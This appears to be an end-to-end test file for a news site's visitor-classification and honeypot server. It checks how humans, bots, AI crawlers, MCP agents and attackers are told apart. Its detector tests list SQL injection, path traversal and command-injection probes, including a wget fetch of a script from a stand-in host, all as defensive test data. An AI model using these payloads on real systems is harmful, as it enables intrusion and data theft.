// End to end: runs the real server on temporary files, sends a cast of visitors through it and checks what
// the log makes of them. Addresses are given the way Hostinger's CDN passes them on.
import test, { after, before } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { CHROME, IP, bot, visitor } from './actors.js';

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'paper-'));
Object.assign(process.env, { DB_HOST: '', DATA_DIR: dir, PORT: '3917', ADMIN_PASSWORD: 'only-for-this-test', BEHIND_PROXY: 'true', NO_PRINTING: 'true', CATCH_UP_ON_START: 'false', SITE_URL: '', ANTHROPIC_API_KEY: '' });
const B = 'http://localhost:3917';
const DATE = '2026-12-30';
const story = (n, headline, section = 'skies') => ({ id: `s${n}`, section, lead: n === 1, kicker: 'SIGHTING', headline, deck: 'A deck.', dateline: 'Basel', paragraphs: ['First paragraph.', 'Second.', 'Third.'], weirdness: 3, aiWritten: true, image: null, original: { title: `Original ${n}`, url: `https://example.org/${n}`, published: `${DATE}T01:00:00Z`, source: 'Example', sourceHomepage: 'https://example.org' } });
const edition = { date: DATE, issue: 84, volume: 1, generatedAt: `${DATE}T06:00:00.000Z`, ai: { used: true, model: 'm' }, weather: 'Fog.', omen: 'Crows.', sections: {}, briefs: [], notes: [], sourceReport: [], stats: {}, articles: [story(1, 'Orb Hovers Over Basel'), story(2, 'Second Story', 'creatures')], retired: [{ ...story(3, 'Dropped Story'), slug: 'dropped-story' }, { ...story(1, 'Old Headline for the Orb'), slug: 'old-headline-for-the-orb' }] };
fs.mkdirSync(path.join(dir, 'editions'), { recursive: true });
fs.writeFileSync(path.join(dir, 'editions', `${DATE}.json`), JSON.stringify(edition));

// No outside calls: OpenAI's address list is played back, everything else fails like an unreachable host.
const realFetch = globalThis.fetch;
globalThis.fetch = (url, init) => {
  if (String(url).startsWith(B)) return realFetch(url, init);
  if (String(url) === 'https://openai.com/gptbot.json') return Promise.resolve(new Response(JSON.stringify({ prefixes: [{ ipv4Prefix: '20.171.206.0/24' }] })));
  return Promise.reject(new Error('offline'));
};

let server, api, tracker, db;
before(async () => {
  ({ server } = await import('../src/server.js'));
  tracker = await import('../src/traffic/tracker.js');
  db = await import('../src/traffic/db.js');
  await new Promise((r) => (server.listening ? r() : server.once('listening', r)));
  const res = await realFetch(`${B}/paraworld/login`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ password: 'only-for-this-test' }) });
  assert.equal(res.status, 200);
  const cookie = res.headers.get('set-cookie').split(';')[0];
  api = async (p) => {
    await tracker.flush();
    const r = await realFetch(`${B}/paraworld/api/${p}`, { headers: { cookie } });
    return r.headers.get('content-type')?.includes('json') ? r.json() : r.text();
  };
});
after(async () => {
  server.closeAllConnections();
  await new Promise((r) => server.close(r));
  await db.closeTraffic();
  fs.rmSync(dir, { recursive: true, force: true });
  setTimeout(() => process.exit(), 50).unref();
});
const settle = (ms = 60) => new Promise((r) => setTimeout(r, ms));
/** What the log says about the latest request to a path. */
const seen = async (p, q = '') => {
  await settle();
  await tracker.flush();
  await tracker.flush();
  return (await api(`hits?limit=500${q}`)).find((h) => h.path === p);
};

test('a person reading an article is one of the living, and is not followed', async () => {
  const v = visitor(B, IP.swisscom, { ...CHROME, referer: 'https://www.google.com/search?q=secret+question' });
  const { text } = await v.go(`/2026/12/30/orb-hovers-over-basel?utm=x`);
  await v.signal(text);
  await v.signal(text, { i: true, d: 42, s: 80 });
  const h = await seen('/2026/12/30/orb-hovers-over-basel');
  assert.equal(h.kind, 'human', h.why);
  assert.deepEqual([h.ip, h.city, h.lat, h.vid, h.qs, h.fp, h.ref], ['213.55.242.0', null, null, null, null, null, 'www.google.com']);
  assert.deepEqual([h.cc, h.dwell, h.scroll, h.caps & 6], ['CH', 42, 80, 6]);
});

test('whoever turns out to be a person later leaves nothing finer behind either', async () => {
  const v = visitor(B, '213.55.244.7', { ...CHROME, referer: 'https://forum.example/private/thread?id=7' });
  const { text } = await v.go('/archive?q=my+own+question');
  const before = await seen('/archive');
  assert.deepEqual([before.kind, before.qs], ['unclear', 'q=my+own+question']);
  await v.signal(text);
  await v.signal(text, { i: true, d: 30, s: 50 });
  const h = await seen('/archive');
  assert.deepEqual([h.kind, h.qs, h.fp, h.ref], ['human', null, null, 'forum.example'], h.why);
});

test('a page Google fetched ahead for somebody searching still belongs to a person', async () => {
  const v = visitor(B, '66.249.93.40', { ...CHROME, 'sec-purpose': 'prefetch;anonymous-client-ip' });
  const { text } = await v.go('/section/ghosts-hauntings');
  assert.equal((await seen('/section/ghosts-hauntings')).kind, 'unclear');
  await visitor(B, '84.74.1.1', CHROME).signal(text, { i: true, d: 20, s: 40 }); // the reader's own address
  const h = await seen('/section/ghosts-hauntings');
  assert.deepEqual([h.kind, h.caps & 6], ['human', 6], h.why);
});

test('names that only sound like bots', async () => {
  const { identify } = await import('../src/traffic/species.js');
  const phone = 'Mozilla/5.0 (Linux; Android 14; CUBOT NOTE 50) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Mobile Safari/537.36';
  for (const ua of [phone, phone.replace('CUBOT NOTE 50', 'M2102J20SG').replace('Mobile', 'SogouMobileBrowser/5.9 Mobile'), 'Lynx/2.9.2 libwww-FM/2.14 SSL-MM/1.4.1', 'w3m/0.5.3+git20230121', 'Links (2.29; Linux 6.1 x86_64; GNU C 12.2)', 'ELinks/0.17.0 (textmode; Linux; 80x25-2)']) assert.equal(identify(ua), null, ua);
  assert.equal(identify('Sogou web spider/4.0(+http://www.sogou.com/docs/help/webmasters.htm#07)').name, 'Sogou Spider');
  assert.equal(identify('Mozilla/5.0 (compatible; StrangeBot/1.0)').name, 'StrangeBot');
});

test('Markdown goes only to those who prefer it', async () => {
  const { wantsMarkdown } = await import('../src/traffic/species.js');
  for (const a of ['text/markdown', 'text/markdown, text/html, */*', 'text/markdown, */*', 'text/html;q=0.8, text/markdown']) assert.equal(wantsMarkdown(a), true, a);
  for (const a of ['*/*, text/markdown;q=0.1', '*/*', undefined, 'text/html, text/markdown', 'text/markdown;q=0', 'text/*, text/markdown;q=0.5']) assert.equal(wantsMarkdown(a), false, String(a));
});

test('a browser that shows no life stays unexplained', async () => {
  await visitor(B, '213.55.243.9', CHROME).go('/section/cryptids');
  assert.equal((await seen('/section/cryptids')).kind, 'unclear');
});

test('GPTBot is believed only from OpenAI addresses', async () => {
  const ua = 'Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.3; +https://openai.com/gptbot)';
  await visitor(B, IP.gptbot, bot(ua)).go('/about');
  const real = await seen('/about');
  assert.deepEqual([real.kind, real.bot, real.vfy, real.ip], ['ai', 'GPTBot', 'verified', IP.gptbot]);
  await visitor(B, IP.hetzner, bot(ua)).go('/archive');
  const fake = await seen('/archive');
  assert.deepEqual([fake.kind, fake.vfy], ['disguised', 'fake']);
  assert.match(fake.why, /does not belong to OpenAI/);
});

test('a scraper in a data centre dressed as Chrome is a shapeshifter', async () => {
  await visitor(B, IP.aws, { 'user-agent': CHROME['user-agent'], accept: '*/*' }).go('/section/ufo-uap');
  const h = await seen('/section/ufo-uap');
  assert.equal(h.kind, 'disguised', h.why);
  assert.ok(h.city && h.lat && h.host);
});

test('attackers are recognized by what they ask for, wherever they aim it', async () => {
  const v = visitor(B, '45.155.205.7', bot('Mozilla/5.0 zgrab/0.x'));
  assert.equal((await v.go('/wp-login.php')).status, 404);
  assert.equal((await v.go(`/archive?q=${encodeURIComponent("x' UNION SELECT password FROM users--")}`)).status, 200);
  await v.post('/xmlrpc.php', 'log=admin&pwd=hunter2&cmd=;cat /etc/passwd', 'application/x-www-form-urlencoded');
  const probe = await seen('/xmlrpc.php');
  assert.equal(probe.kind, 'attack');
  assert.ok(probe.note.kinds.includes('path traversal') && probe.note.credentials);
  assert.ok(!JSON.stringify(await api('hits?limit=500')).includes('hunter2'), 'passwords are never stored');
  assert.deepEqual((await seen('/archive', '&kind=attack')).note.kinds, ['SQL injection']);
});

test('people are not mistaken for attackers', async () => {
  const { attacksIn } = await import('../src/traffic/species.js');
  for (const p of ["/archive?q=o'brien and the 1=ones", '/archive?q=union jack ghosts', '/archive?q=select committee on UFOs', '/2026/12/30/shell-found-on-beach', '/sitemap.xml.gz', '/.well-known/security.txt', '/app.js.map', '/openapi.json', '/archive?q=drop in the ocean', '/favicon.ico',
    '/archive?q=sleep (paralysis)', "/archive?q='bigfoot' or 'sasquatch'", '/archive?q=aliens; update on Grusch', '/archive?q=union pacific ghost train select stories', '/archive?q=medieval(ghosts)', '/archive?q=sonar | ping',
    '/archive?q=big cat | cat sightings', '/archive?q=powershell', '/archive?q=ghosts.../orbs', "/archive?q=the watchers' update", '/archive?q=sleep (3 am)']) assert.deepEqual(attacksIn(p), [], p);
  for (const p of ['/2026/10/08/wordpress-blogger-films-ghost', '/2026/10/08/profiler-of-the-fbi-saw-bigfoot', '/2026/10/08/horizon']) assert.deepEqual(attacksIn(p, '', 200), [], p);
  for (const p of ["/?id=1' or '1'='1", '/?id=1 or 1=1', '/?id=1) and 8=8--', '/?id=1 union/**/all select 1,2', '/?id=-1 union select 1', "/?id=1;drop table users", '/?id=1 and sleep(5)', "/?q=x' and pg_sleep(5)--", "/?q=');insert into a values(1)", '/?f=../../etc/passwd', '/?f=....//x/../y', '/?c=;id', '/?c=|cat /etc/hosts', '/?c=;wget http://x.example/a.sh', '/?c=`whoami`', '/?c=|ping -c 3 1.2.3.4', '/?c=powershell -enc AAAA', '/?c=$(id)', '/?c=eval(1)']) assert.equal(attacksIn(p, '', 200).length > 0, true, p);
});

test('no request can block the server with a pattern that backtracks', async () => {
  const { attacksIn, identify, headerTells, wantsMarkdown } = await import('../src/traffic/species.js');
  const { readSignature } = await import('../src/traffic/signature.js');
  const quick = (what, run) => {
    const start = performance.now();
    run();
    const ms = performance.now() - start;
    assert.ok(ms < 150, `${what.slice(0, 40)}: ${Math.round(ms)} ms`);
  };
  for (const n of [40, 800]) quick('signature', () => readSignature({ signature: 'a=:x:', 'signature-input': `a=()${';b=""'.repeat(n)};` }));
  for (const piece of ['{{1', '{{', '1 ', "' ", "'(", 'union ', 'union/**/', 'union(', 'or ', '<', '${', ';', '; ', '|cat ', '`', '../', '.', '/', 'a.', ' order by 1 ', "') or ('", '1=', 'sleep(', 'config.', 'wp-', '%25', '-', '; update a ', '\t']) {
    const text = piece.repeat(Math.ceil(16000 / piece.length));
    quick(`path ${piece}`, () => attacksIn(`/${text}`));
    quick(`body ${piece}`, () => attacksIn('/x', text));
    quick(`name ${piece}`, () => { identify(text.slice(0, 600)); headerTells({ 'sec-ch-ua': text, accept: text }, text.slice(0, 600)); wantsMarkdown(`text/markdown${text}`); });
    quick(`signed ${piece}`, () => readSignature({ signature: 'a=:x:', 'signature-input': `a=(${text.slice(0, 3900)}`, 'signature-agent': text }));
  }
});

test('a browser says what it is built on', async () => {
  const { headerTells } = await import('../src/traffic/species.js');
  const points = (ua) => headerTells({ ...CHROME, 'user-agent': ua, 'sec-ch-ua': undefined }, ua).filter(([, why]) => /not which one/.test(why)).length;
  assert.equal(points('Mozilla/5.0 (Windows NT 10.0; Win64; x64)'), 1);
  for (const ua of [CHROME['user-agent'], 'Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0', 'Mozilla/5.0 (iPhone; CPU iPhone OS 19_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.1 Mobile/15E148 Safari/604.1', 'Mozilla/5.0 (Windows NT 10.0; Trident/7.0; rv:11.0) like Gecko']) assert.equal(points(ua), 0, ua);
});

test('nobody can hide from the log', async () => {
  const v = visitor(B, '45.9.1.1', { ...CHROME, 'signature-input': 'constructor=();tag="web-bot-auth"', signature: 'a=b' });
  await v.go('/hidden-visit');
  assert.equal((await seen('/hidden-visit')).st, 404);
  await v.go('/admin/config.json');
  assert.equal((await seen('/admin/config.json')).trap, 'probe');
  await v.go('/signal/wp-login.php');
  assert.ok(await seen('/signal/wp-login.php'));
});

test('one person cannot make another look like a machine', async () => {
  const machine = visitor(B, IP.hetzner, bot('curl/8'));
  const bait = /href="(\/wire\/[a-z0-9]+)"/.exec((await machine.go('/about')).text)[1];
  const reader = visitor(B, '213.55.246.62', CHROME);
  const { text } = await reader.go('/about');
  await reader.signal(text, { i: true, d: 9, s: 9 });
  await reader.go(bait, { headers: { 'sec-fetch-site': 'cross-site', referer: 'https://forum.example/' } }); // a posted link
  await reader.go('/logo?x=../../etc/passwd', { headers: { 'sec-fetch-site': 'cross-site', 'sec-fetch-dest': 'image', 'sec-fetch-mode': 'no-cors' } }); // an embedded picture
  await reader.go('/archive?q=European+Union+select+committee+on+UFOs', { headers: { 'sec-fetch-site': 'same-origin' } });
  for (const p of ['/logo', '/archive', bait]) {
    const h = await seen(p);
    assert.deepEqual([h.kind, h.ip, h.city], ['human', '213.55.246.0', null], `${p}: ${h.why}`);
  }
  const own = visitor(B, '213.55.246.99', CHROME); // but whoever takes the bait it was handed is caught
  await own.go(/href="(\/wire\/[a-z0-9]+)"/.exec((await own.go('/about')).text)[1]);
  assert.equal((await seen('/about', '&kind=disguised'))?.kind, 'disguised');
});

test('nobody passes for alive with a made-up report or a borrowed page', async () => {
  const scraper = visitor(B, '95.216.7.7', CHROME);
  const { text } = await scraper.go('/section/occult-esoteric');
  await scraper.signal(text, { i: true, d: 5, s: 5 });
  assert.notEqual((await seen('/section/occult-esoteric')).kind, 'human');
  assert.deepEqual([(await seen('/section/occult-esoteric')).kind, (await seen('/section/occult-esoteric')).ip], ['unclear', '95.216.7.0'], 'could still be somebody behind a VPN');
  const { judge } = await import('../src/traffic/species.js');
  const base = { caps: 7, attacks: new Set(), baits: new Set(), tells: [], ua: 'x', hosting: true, perMinute: 2, pages: 3 };
  assert.deepEqual([judge({ ...base, relay: true }).kind, judge(base).kind, judge({ ...base, relay: true, caps: 0 }).score, judge({ ...base, perMinute: 60 }).kind], ['human', 'unclear', 35, 'disguised']);
  const accomplice = visitor(B, '73.5.5.5', CHROME);
  await accomplice.go('/section/weird-news');
  await accomplice.signal(text, { i: true, d: 5, s: 5 });
  assert.equal((await seen('/section/weird-news')).kind, 'unclear');
});

test('a person cannot be followed through the search box, and odd headers are not kept', async () => {
  const [{ vid }] = await db.query("SELECT vid FROM pn_hits WHERE kind = 'human' LIMIT 1");
  for (const q of [`hits?q=${vid}`, `hits?vid=${vid}`]) assert.deepEqual(await api(q), [], q);
  assert.equal((await api(`visitors?q=${vid}`)).total, 0);
  const pot = await api('honeypot?st=200'); // its own question: answers are remembered for a few seconds
  assert.ok([...pot.understood, ...pot.letters].every((d) => d.givenTo !== vid));
  const v = visitor(B, '213.55.200.9', { ...CHROME, 'client-ip': '213.55.200.9', apikey: 'sk-live-123456', ...Object.fromEntries(Array.from({ length: 32 }, (_, i) => [`x-filler-${i}`, 'y'.repeat(290)])) });
  await v.go('/section/ancient-mysteries');
  const file = await api(`visitor/${(await seen('/section/ancient-mysteries')).vid}`);
  assert.equal(file.headers['client-ip'], '(value not kept)');
  assert.ok(file.headers['accept-language'] && !JSON.stringify(file).includes('sk-live') && !JSON.stringify(file).includes('213.55.200.9'));
});

test('the maze: hidden links lead somewhere, show who was handed them, and end', async () => {
  const giver = visitor(B, IP.gptbot, bot('GPTBot/1.3'));
  const { text } = await giver.go('/');
  let next = /href="(\/wire\/[a-z0-9]+)"/.exec(text)[1];
  assert.match(text, /<div hidden aria-hidden="true">/);
  const crawler = visitor(B, IP.aws, { 'user-agent': CHROME['user-agent'], accept: '*/*', 'accept-language': 'en' });
  let depth = 0;
  while (next && depth < 20) {
    const page = await crawler.go(next);
    assert.equal(page.status, 200);
    assert.match(page.headers.get('x-robots-tag'), /noindex/);
    next = /<li><a href="(\/wire\/[^"]+)"/.exec(page.text)?.[1];
    depth++;
  }
  assert.equal(depth, 11, 'ten levels below the entrance');
  await settle();
  const pot = await api('honeypot');
  const explorer = pot.explorers.find((e) => e.depth === 10);
  assert.deepEqual([explorer.kind, explorer.chan, explorer.pages], ['disguised', 'hidden link', 11]);
  assert.equal(pot.trails.find((t) => t.trap === 'maze').fromBot, 'GPTBot');
  assert.equal((await crawler.go('/wire/lhpk4pgqr9zi0cflx')).status, 404, 'forged tokens lead nowhere');
});

test('robots.txt bait, spam form', async () => {
  const v = visitor(B, IP.hetzner, bot('SomeCrawler/2.0'));
  await v.go('/robots.txt');
  await v.go('/vault/');
  const h = await seen('/vault/');
  assert.deepEqual([h.trap, h.chan, h.kind], ['vault', 'robots.txt', 'other']);
  assert.match(h.why, /robots\.txt closes/);
  const page = (await v.go('/about')).text;
  await v.post(/action="([^"]+)"/.exec(page)[1], 'name=Bob+Real&website=http://spam.example&message=buy+at+http://pills.example/x+bob@real.example', 'application/x-www-form-urlencoded');
  const letter = (await api('hits?trap=letters'))[0];
  assert.deepEqual(letter.note.links, ['spam.example', 'pills.example']);
  assert.ok(!JSON.stringify(letter).includes('bob@real'));
});

test('an agent that reads: Markdown, the desk, and an address only described in words', async () => {
  const v = visitor(B, '83.77.1.2', { 'user-agent': 'Claude-User (claude-code/2.1.358; +https://support.anthropic.com/)', accept: 'text/markdown, text/html, */*' });
  const md = await v.go('/2026/12/30/orb-hovers-over-basel');
  assert.match(md.headers.get('content-type'), /text\/markdown/);
  assert.match(md.text, /^# Orb Hovers Over Basel/);
  const desk = /\]\((http[^)]+\/agents\/[a-z0-9]+)\)/.exec(md.text)[1].replace(/^https?:\/\/[^/]+/, '');
  const page = await v.go(desk);
  const t = /\/agents\/([a-z0-9]+)\/index-/.exec(page.text)[1];
  assert.ok(!page.text.includes('index-december'), 'the answer is not given away');
  assert.equal((await v.go(`/agents/${t}/index-december`)).status, 200);
  await v.go(`/agents/${t}/hello/claude-code`);
  const h = await seen(`/agents/${t}/index-december`);
  assert.deepEqual([h.kind, h.bot, h.trap, h.note.right, h.caps & 16], ['agent', 'Claude Code', 'riddle', true, 16]);
  await v.go(`/agents/${t}/hello/<script>alert(1)</script>`);
  const pot = await api('honeypot?trap=hello');
  assert.ok(pot.understood.some((d) => d.trap === 'hello' && d.note?.name === 'claude-code' && d.given < d.ts));
});

test('a crawler that copies the description literally has not read it', async () => {
  const v = visitor(B, IP.aws, bot('regexbot/1.0'));
  const t = /\/agents\/([a-z0-9]+)\/hello/.exec((await v.go('/agents')).text)[1];
  await v.go(`/agents/${t}/hello/your-product-name`);
  assert.equal((await seen(`/agents/${t}/hello/your-product-name`)).caps & 16, 0);
});

test('MCP: both protocol generations, and only tool use makes an agent', async () => {
  const v = visitor(B, IP.hetzner, bot('mcp-client/9'));
  const rpc = async (body, headers = {}) => { const r = await v.go('/mcp', { method: 'POST', body: JSON.stringify({ jsonrpc: '2.0', ...body }), headers: { 'content-type': 'application/json', ...headers } }); return { status: r.status, ...(r.text ? JSON.parse(r.text) : {}) }; };
  const hello = await rpc({ id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'Infrawatch', version: '1' } } });
  assert.equal(hello.result.protocolVersion, '2025-06-18');
  assert.equal((await rpc({ method: 'notifications/initialized' })).status, 202);
  await settle();
  assert.equal((await seen('/mcp')).kind, 'other', 'introducing itself is what scanners do too');
  const meta = { 'io.modelcontextprotocol/protocolVersion': '2026-07-28', 'io.modelcontextprotocol/clientCapabilities': {}, 'io.modelcontextprotocol/clientInfo': { name: 'agent-x', version: '3' } };
  const modern = { 'mcp-protocol-version': '2026-07-28', 'mcp-method': 'tools/call', 'mcp-name': `=?base64?${Buffer.from('read_story').toString('base64')}?=` };
  const read = await rpc({ id: 2, method: 'tools/call', params: { name: 'read_story', arguments: { path: '/2026/12/30/orb-hovers-over-basel' }, _meta: meta } }, modern);
  assert.match(read.result.content[0].text, /First paragraph/);
  assert.equal(read.result.resultType, 'complete');
  assert.equal((await rpc({ id: 3, method: 'tools/list', params: { _meta: meta } }, { 'mcp-protocol-version': '2025-11-25' })).error.code, -32020);
  assert.equal((await rpc({ id: 4, method: 'tools/call', params: { name: 'read_story', arguments: { path: '../../etc/passwd' } } })).result.isError, true);
  assert.equal((await rpc({ id: 5, method: 'nope' })).error.code, -32601);
  assert.equal((await rpc({ id: 6, method: 'tools/list', params: { _meta: meta } }, { 'mcp-protocol-version': '2026-07-28' })).error.code, -32020, 'Mcp-Method is required');
  assert.equal((await rpc({ id: 7, method: 'tools/list' }, { origin: 'https://evil.example' })).status, 403);
  assert.equal((await rpc({ id: 8, method: 'tools/list' }, { 'mcp-protocol-version': '1999-01-01' })).status, 400);
  assert.equal((await rpc({ id: 9, method: 'tools/list' }, { 'mcp-protocol-version': '2026-07-28' })).error.code, -32020, 'header and message disagree');
  assert.equal((await v.go('/mcp', { method: 'POST', body: '[{"jsonrpc":"2.0","id":1,"method":"ping"}]', headers: { 'content-type': 'application/json' } })).status, 400);
  const h = await seen('/mcp');
  assert.equal(h.kind, 'agent');
});

test('a swarm behind home connections gives itself away', async () => {
  const headers = { ...CHROME, 'user-agent': CHROME['user-agent'].replace('156', '149'), 'sec-ch-ua': '"Chromium";v="149", "Google Chrome";v="149", "Not?A_Brand";v="24"', 'accept-language': 'en-US' };
  for (let n = 0; n < 20; n++) await visitor(B, IP.comcast(n), headers).go('/2026/12/30/');
  await seen('/2026/12/30/');
  await settle();
  const list = (await api('hits?limit=500&page=edition')).filter((h) => h.org?.includes('Comcast') || h.why.includes('identical'));
  assert.equal(list.length, 20);
  assert.ok(list.every((h) => /identical headers/.test(h.why)), list[0].why);
});

test('links to reprinted stories stay alive', async () => {
  const v = visitor(B, IP.swisscom, CHROME);
  assert.equal((await v.go('/2026/12/30/dropped-story')).status, 200);
  const moved = await v.go('/2026/12/30/old-headline-for-the-orb');
  assert.deepEqual([moved.status, moved.headers.get('location')], [301, '/2026/12/30/orb-hovers-over-basel']);
  const markdown = await v.go('/2026/12/30/old-headline-for-the-orb.md');
  assert.deepEqual([markdown.status, markdown.headers.get('location')], [301, '/2026/12/30/orb-hovers-over-basel.md']);
});

test('nothing public is cached by the CDN, and nothing private is public', async () => {
  const v = visitor(B, IP.swisscom, CHROME);
  for (const p of ['/', '/about', '/robots.txt', '/sitemap.xml', '/feed.xml', '/index.md', '/llms.txt', '/nope', '/2026/12/30', '/wire/x', '/wp-login.php']) assert.match((await v.go(p)).headers.get('cache-control'), /private, no-store/, p);
  for (const p of ['overview', 'map', 'honeypot', 'hits', 'live', 'system', 'export.csv', 'visitor/aaaaaaaaaaaa']) assert.equal((await v.go(`/paraworld/api/${p}`)).status, 401, p);
  assert.equal((await v.go('/paraworld/api/hits', { headers: { cookie: `pn_admin=${Date.now() + 1e9}.${'a'.repeat(43)}` } })).status, 401);
});

test('the numbers agree with each other, filters hold, exports are safe', async () => {
  await tracker.flush();
  const all = await api('overview');
  const sum = (list, key = 'hits') => list.reduce((a, r) => a + r[key], 0);
  assert.equal(sum(all.species), all.total.hits);
  assert.equal(sum(all.timeline), all.total.hits);
  assert.equal(sum(all.pages), all.total.hits);
  const map = await api('map');
  assert.equal(sum(map.points, 'n') + map.unplaced, all.total.hits);
  assert.ok((await api('hits?machines=1&limit=500')).every((h) => !['human', 'unclear'].includes(h.kind)));
  assert.ok((await api('hits?cc=US&limit=500')).every((h) => h.cc === 'US'));
  assert.deepEqual(await api("hits?q=%25%27%20OR%201%3D1"), []);
  assert.ok((await api('live')).hits.length > 10);
  const { list: visitors } = await api('visitors?sort=depth');
  assert.equal(visitors[0].depth, 10);
  const file = await api(`visitor/${visitors[0].vid}`);
  assert.ok(file.hits.length >= 11 && file.headers['accept-language'] && file.received.length);
  const { csvCell } = await import('../src/traffic/analytics.js');
  assert.equal(csvCell('=HYPERLINK("x")'), '"\'=HYPERLINK(""x"")"');
  assert.match(await api('export.csv'), /^time,kind,[\s\S]*\n2026-/); // fetch drops the byte order mark
  const system = await api('system');
  assert.equal(system.health.errors, 0, system.health.lastError?.message);
});

test('signing in works with an outdated cookie still in the browser', async () => {
  const res = await realFetch(`${B}/paraworld/login`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ password: 'only-for-this-test' }) });
  const cookie = `pn_admin=1476c551deadbeef; ${res.headers.get('set-cookie').split(';')[0]}`;
  assert.equal((await realFetch(`${B}/paraworld/api/system`, { headers: { cookie } })).status, 200);
});

test('signing out ends the session everywhere; guessing is limited per household and overall', async () => {
  const post = (p, password, headers = {}) => realFetch(`${B}/paraworld/${p}`, { method: 'POST', headers: { 'content-type': 'application/json', ...headers }, body: JSON.stringify({ password }) });
  const from = (ip) => ({ 'x-real-ip': ip, 'x-forwarded-for': ip });
  const status = async (cookie) => (await realFetch(`${B}/admin/api/status`, { headers: { cookie } })).status;
  const cookie = (await post('login', 'only-for-this-test')).headers.get('set-cookie').split(';')[0];
  await post('logout', '');
  assert.equal(await status(cookie), 200, 'a stranger cannot sign the owner out');
  await post('logout', '', { cookie });
  assert.equal(await status(cookie), 401);

  const answers = [];
  for (let i = 0; i < 7; i++) answers.push((await post('login', 'guess', from(`2a02:1210:1:1::${i + 1}`))).status);
  assert.deepEqual(answers, [401, 401, 401, 401, 401, 429, 429]);
  await Promise.all(Array.from({ length: 26 }, (_, i) => post('login', 'guess', from(`203.0.113.${i + 1}`))));
  let start = Date.now();
  assert.equal((await post('login', 'only-for-this-test', from('198.51.100.1'))).status, 200, 'the owner at a new address still gets in');
  assert.ok(Date.now() - start > 900, 'but only after a second, like everybody who guesses');
  start = Date.now();
  assert.equal((await post('login', 'only-for-this-test')).status, 200, 'the owner, known from before');
  assert.ok(Date.now() - start < 500, 'does not wait');
});
